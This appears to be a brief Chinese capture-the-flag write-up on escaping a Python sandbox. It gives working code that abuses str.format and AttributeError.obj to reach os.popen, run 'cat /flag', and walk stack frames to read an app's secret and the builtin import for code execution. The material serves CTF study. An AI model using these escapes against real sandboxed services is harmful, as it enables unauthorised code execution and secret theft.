漏洞点在`_check_format_string`, 基于模式匹配很容易绕过。但是正常format里面只能得到字符串表示，最多可以泄露全局变量或环境变量（这里执行代码前进行了`os.environ.clear()`，而没法执行函数。

用到attributeError的一个trick，可以拿到实际对象，从而执行函数。

这里`__import__`是自定义的函数，所以可以通过其`__globals__`属性进行逃逸。

```python
try:
    s = "{0.__globals__[os].popen._"+ "}"
    s = s.format(__import__)
except AttributeError as e:
    popen = e.obj
    print(popen('cat /flag').read())
```

通过f_back可以获取app.py的栈帧, 从而读到 secret, 自然也可以拿到builtin的`__import__`, 从而导入任意模块RCE

```python
def new_getattr(obj, attribute):
    fmt = "{0." + attribute + ".ribbit}"
    try:
        fmt.format(obj)
    except AttributeError as e:
        return e.obj  # actually obj.attribute

try:
    raise ValueError("pwn")
except Exception as e:
    tb = new_getattr(e, "__traceback__")
    frame = new_getattr(tb, "tb_frame")
    frame_b = new_getattr(frame, "f_back")
    frame_bb = new_getattr(frame_b, "f_back")
    # print(frame_bb)
    f_g = new_getattr(frame_bb, "f_globals")
```